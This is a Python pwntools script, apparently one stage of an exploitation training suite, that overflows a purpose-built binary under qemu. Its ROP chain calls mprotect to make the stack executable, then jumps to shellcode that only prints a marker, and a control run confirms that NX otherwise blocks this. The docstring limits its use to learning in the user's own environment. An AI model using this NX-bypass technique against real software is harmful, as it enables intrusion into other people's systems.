"""x86_64 版 Lv1-qemu: NX を有効にしたまま mprotect で実行時に外す（exploit_mprotect.py の段階）。

qemu-user はゲストのスタックを常に rw- でマップし、`-z execstack` を見ない。だから
「スタックのシェルコードを走らせる」Lv1 は qemu 越しでは実演できない（SIGSEGV）。
この段階は、ROP で **スタック自身のページ** を RWX にしてから `jmp rsp` で
ペイロード後方のシェルコードへ渡す。スタックのアドレスは知らなくてよい。

  gadget_stack_page : push rsp / pop rdi / and rdi, -4096    （rsp のページを rdi へ）
  gadget_jmp_rsp    : jmp rsp                                 （mprotect の直後に置く）

題材は hello_mprotect（NX 有効・No PIE・カナリア無し）。libc のベースは qemu の
/proc/<pid>/maps から取る。scanf は空白文字で切れるので、ペイロードに 0x09-0x0d /
0x20 が混じったらプロセスごとやり直す（ASLR で libc のアドレスが変わる）。

学習・検証目的のみ。自分が管理している環境でのみ実行すること。
"""
from .common import *

from . import marker as stage_marker




BIN = "hello_mprotect"
# OFFSET = 264 は common.OFFSET を共有（buf[256] + 保存 rbp[8]）
# x86_64 のページは 4KB (0x1000) だが、2 ページ分の 0x2000 は LE 第 2 バイトが 0x20（空白）で
# scanf("%s") に切られるため、空白を含まない 3 ページ分 (0x3000) を指定する（T163）。
MPROTECT_SCANF_SAFE_LEN = 0x3000
PROT_RWX = 7


def shellcodes():
    """空白バイトを含まないシェルコード候補を作る（nop の数で配置をずらして探す）。"""
    # グローバルの arch に頼らない（import 順でアセンブラが変わる。T432）。
    with context.local(arch="amd64", os="linux"):
        base = asm("""
            mov rax, 1
            mov rdi, 1
            lea rsi, [rip + msg]
            mov rdx, 18
            syscall
            mov rax, 60
            xor rdi, rdi
            syscall
        msg:
            .ascii "PWNED_MPROTECT_X64"
        """)
    for pad in range(64):
        sc = b"\x90" * pad + base
        if not any(b in WS for b in sc):
            yield sc


def attempt(sc):
    elf = ELF(binary(BIN), checksec=False)
    c = elf.symbols
    libc = ELF(LIBC_PATH, checksec=False)

    io = spawn(BIN, no_aslr=False)
    # qemu は動的リンカの解決が遅れるので、ゲストの libc が maps に現れるまで短間隔で待つ
    base = None
    for _ in range(40):
        base = libc_base(io.pid, tries=1)
        if base is not None:
            break
        time.sleep(0.02)
    if base is None:
        io.close()
        return None
    libc.address = base

    chain = flat_arch(
        p64(c["gadget_stack_page"]),                      # rdi = rsp & ~0xfff
        p64(c["gadget_pop_rsi"]), p64(MPROTECT_SCANF_SAFE_LEN),
        p64(c["gadget_pop_rdx"]), p64(PROT_RWX),
        p64(libc.symbols["mprotect"]),
        p64(c["gadget_jmp_rsp"]),                         # ← この先のシェルコードへ
        sc,
    )
    payload = flat_arch(b"A" * OFFSET, chain)
    if any(b in WS for b in payload):
        io.close()
        return False                      # 空白が混じった。ASLR で値が変わるのでやり直す

    io.sendline(payload)                  # scanf が 1 行として食う
    io.shutdown("send")                   # EOF → ループ終了 → main が ret
    out = io.recvall(timeout=5)
    io.close()
    print(out[-OUT_TAIL:])
    return stage_marker(17).encode() in out  # 文字列はシェルコード内にある（台帳の外）


def _control_nx_blocks_stack(sc_candidates) -> bool:
    """対照実験: `mprotect` を呼ばずに `jmp rsp` でスタックのコードへ飛ぶと SIGSEGV (-11) になる（T357）。"""
    elf = ELF(binary(BIN), checksec=False)
    jmp_rsp = p64(elf.symbols["gadget_jmp_rsp"])
    for sc in sc_candidates:
        payload = flat_arch(b"A" * OFFSET, jmp_rsp, sc)
        if any(b in WS for b in payload):
            continue
        io = spawn(BIN, no_aslr=False)
        try:
            io.sendline(payload)
            io.shutdown("send")
            out = io.recvall(timeout=5)
            rc = io.poll(block=True)
            log.info(f"対照（mprotect 無し）: exit={rc}（SIGSEGV=-11 が期待値）")
            return rc == -11 and stage_marker(17).encode() not in out
        finally:
            io.close()
    return False


def main():
    if not _control_nx_blocks_stack(shellcodes()):
        log.failure("対照実験（mprotect 無し）で NX による SIGSEGV を確認できなかった")
        return False
    for sc in shellcodes():               # 空白を含まないシェルコードを選ぶ
        for i in range(1, 41):
            r = attempt(sc)
            if r is None:
                log.failure("libc のベースが読めなかった")
                return False
            if r:
                log.success("スタックのページを mprotect して jmp rsp で実行できた (attempt %d)", i)
                return True
        log.info("このシェルコード配置では当たらなかったので、nop を増やしてやり直す")
    log.failure("どのシェルコード候補でもスタックの実行化に届かなかった")
    return False


def run() -> bool:
    """段階を実行して成否を返す（T338）。"""
    return run_main(main)
